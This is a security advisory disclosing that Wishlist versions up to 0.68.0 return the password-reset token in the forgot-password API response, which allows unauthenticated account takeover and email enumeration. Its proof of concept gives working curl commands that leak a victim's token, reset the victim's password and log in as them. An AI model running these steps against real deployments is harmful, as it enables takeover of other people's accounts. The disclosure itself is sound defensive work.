---
title: Password-reset token returned in forgot-password API response
summary: Wishlist's forgot-password page hands the reset token straight back to whoever asked, so anyone who knows an account's email can take it over.
ghsa: GHSA-fvgw-rxcw-57jq
repo: cmintey/wishlist
severity: high
cwes: [CWE-200, CWE-640]
ecosystem: self-hosted
packages:
  - { name: 'ghcr.io/cmintey/wishlist:latest', affected: '<= 0.68.0', patched: '>= 0.69.0' }
fixes:
  - https://github.com/cmintey/wishlist/pull/818
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: cmintey, role: remediation_developer }
timeline:
  - { date: 2026-10-15, event: reported }
  - { date: 2026-10-16, event: triaged }
  - { date: 2026-10-16, event: patched }
  - { date: 2026-10-23, event: released, note: 0.69.0 }
  - { date: 2026-11-04, event: published }
links:
  - { label: 0.69.0 release notes, url: 'https://github.com/cmintey/wishlist/releases/tag/v0.69.0' }
---

## Summary

The public `/forgot-password` endpoint returns the raw password-reset token in its HTTP response body to any unauthenticated requester. Anyone who knows (or guesses) a registered email address can read that account's reset token straight from the response, then use it to set a new password through `/reset-password`. This gives unauthenticated takeover of any account, including administrators.

## Proof of concept

Reproduced against a default `ghcr.io/cmintey/wishlist:v0.68.0` instance. No authentication or prior session is used until the final login, which demonstrates the attacker now owns the account.

```bash
# 1. Leak the victim's reset token (unauthenticated).
curl -s -H 'Origin: http://localhost:3280' \
  --data-urlencode 'email=victim@example.com' \
  http://localhost:3280/forgot-password
# -> {"type":"success",...,"data":"[{\"success\":1,\"token\":2},true,\"<96-hex-token>\"]"}
# A non-existent email returns token null, so the same response also enumerates valid accounts.

# 2. Resolve the token to its user and reset-row id (unauthenticated).
curl -s -H 'Origin: http://localhost:3280' \
  'http://localhost:3280/reset-password?token=<token>'
# page data contains {"userId":"<victim-user-id>","id":"<reset-row-id>"}

# 3. Set a new password for the victim (unauthenticated).
curl -s -H 'Origin: http://localhost:3280' \
  --data-urlencode 'password=Attacker-Chosen-Pw-1' \
  --data-urlencode 'userId=<victim-user-id>' \
  --data-urlencode 'id=<reset-row-id>' \
  'http://localhost:3280/reset-password?token=<token>'
# -> {"type":"redirect","status":302,"location":"/"}  (password changed, sessions invalidated)

# 4. Log in as the victim with the attacker-chosen password -> account taken over :0
```

`forgot-password/+page.server.ts` generates the token, stores its hash, emails it only when SMTP is enabled, and then returns `{ success: true, token }` regardless. The token value is never used by the forgot-password page, which only ever shows "check your email", so it is dead data that only an attacker reading the raw response extracts. The reset flow itself is otherwise sound (the token hash is looked up and bound to the user), so the single missing control is not returning the token to the client.

## Impact

Unauthenticated account takeover of any user, including administrators, given only a registered email address. The same endpoint confirms which emails are registered, so an attacker can enumerate accounts first. This is distinct from the previously published reset-flow issue (GHSA-xcm2-m42q-j7cw), which required authentication and abused a client-supplied `userId`; that path is now fixed, while this token disclosure remains.
